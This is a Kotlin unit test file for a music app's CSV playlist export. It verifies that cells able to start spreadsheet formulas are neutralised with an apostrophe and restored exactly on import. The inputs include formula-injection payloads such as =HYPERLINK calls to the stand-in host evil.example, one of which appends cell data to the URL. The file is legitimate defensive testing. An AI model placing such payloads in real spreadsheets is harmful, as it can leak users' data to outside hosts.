package com.auvalys.music.feature.backup

import com.auvalys.music.core.db.SongEntity
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

/** The CSV export cannot carry a spreadsheet formula, and the import gives every title back exactly (security audit SEC-17). */
class CsvGuardTest {
    private fun song(id: String, title: String, artists: String = "Dewa 19", album: String? = null) = SongEntity(id = id, title = title, artistNames = artists, albumTitle = album)

    @Test
    fun aCellThatCouldBeAFormulaGetsAnApostrophe() {
        assertEquals("'=HYPERLINK(\"http://evil.example\",\"x\")", CsvGuard.guard("=HYPERLINK(\"http://evil.example\",\"x\")"))
        assertEquals("'+1+1", CsvGuard.guard("+1+1"))
        assertEquals("'-2+3", CsvGuard.guard("-2+3"))
        assertEquals("'@SUM(A1)", CsvGuard.guard("@SUM(A1)"))
        assertEquals("'\tcmd", CsvGuard.guard("\tcmd"))
        assertEquals("'\rcmd", CsvGuard.guard("\rcmd"))
        // apostrophes already in front of such a character count too
        assertEquals("''=1", CsvGuard.guard("'=1"))
        assertEquals("'''-1", CsvGuard.guard("''-1"))
    }

    @Test
    fun anyOtherCellIsLeftAlone() {
        for (s in listOf("", "Separuh Aku", "1999", "(Remix)", "x=1", "a-b", "a@b", "'Til Tuesday", "''", "'", "Don't", "Hati-Hati di Jalan", "a\tb", " =1")) {
            assertEquals(s, CsvGuard.guard(s))
        }
    }

    @Test
    fun unguardTakesOffExactlyTheApostropheTheExportAdded() {
        for (s in listOf("=1+1", "+62", "-Hello", "@home", "\tx", "'=1", "''-1", "=HYPERLINK(\"a\",\"b\")", "Separuh Aku", "'Til Tuesday", "'", "''", "", "Don't", "'x")) {
            assertEquals("round trip of '$s'", s, CsvGuard.unguard(CsvGuard.guard(s)))
        }
        // a cell that was never guarded, or only has an apostrophe in front of a normal character, is not changed
        assertEquals("'x", CsvGuard.unguard("'x"))
        assertEquals("=1", CsvGuard.unguard("=1"))
    }

    @Test
    fun theExportedFileHasNoCellThatStartsAFormula() {
        val csv =
            PlaylistExport.csv(
                listOf(
                    song("dQw4w9WgXcQ", "=HYPERLINK(\"http://evil.example/?x=\"&A1,\"Klik\")", artists = "+Evil, @Artist", album = "-Album"),
                    song("aaaaaaaaaa1", "Separuh Aku", album = "Dewa 19"),
                ),
            )
        val table = Csv.parse(csv)
        for (row in table.rows.drop(1)) {
            for (cell in row) assertFalse("a cell starts a formula: $cell", cell.isNotEmpty() && cell[0] in "=+-@\t\r")
        }
        assertTrue(csv.contains("'=HYPERLINK("))
    }

    @Test
    fun theTitlesComeBackExactlyThroughExportAndImport() {
        val titles = listOf("=1+1", "+62 Hello", "-Hati-Hati", "@home", "'=already", "''-more", "Separuh Aku", "Don't Stop", "Comma, Title", "=A1,B2", "'Til Tuesday")
        val songs = titles.mapIndexed { i, t -> song("id%09d".format(i).padEnd(11, 'x').take(11), t, artists = if (i % 2 == 0) "-Artist One, +Artist Two" else "Dewa 19", album = "=Album") }
        val csv = PlaylistExport.csv(songs)
        val table = Csv.parse(csv)
        val rows = CsvRows.convert(table, CsvDetect.detect(table))
        assertEquals(titles.size, rows.size)
        for ((i, row) in rows.withIndex()) {
            assertEquals("title $i", titles[i], row.title)
            assertEquals("artists $i", if (i % 2 == 0) listOf("-Artist One", "+Artist Two") else listOf("Dewa 19"), row.artists)
        }
    }

    @Test
    fun aFileFromAnotherAppIsReadAsBefore() {
        val table = Csv.parse("Title,Artist\n-Hello,Adele\n'quoted,Someone\n")
        val rows = CsvRows.convert(table, CsvDetect.detect(table))
        assertEquals(listOf("-Hello", "'quoted"), rows.map { it.title })
    }
}
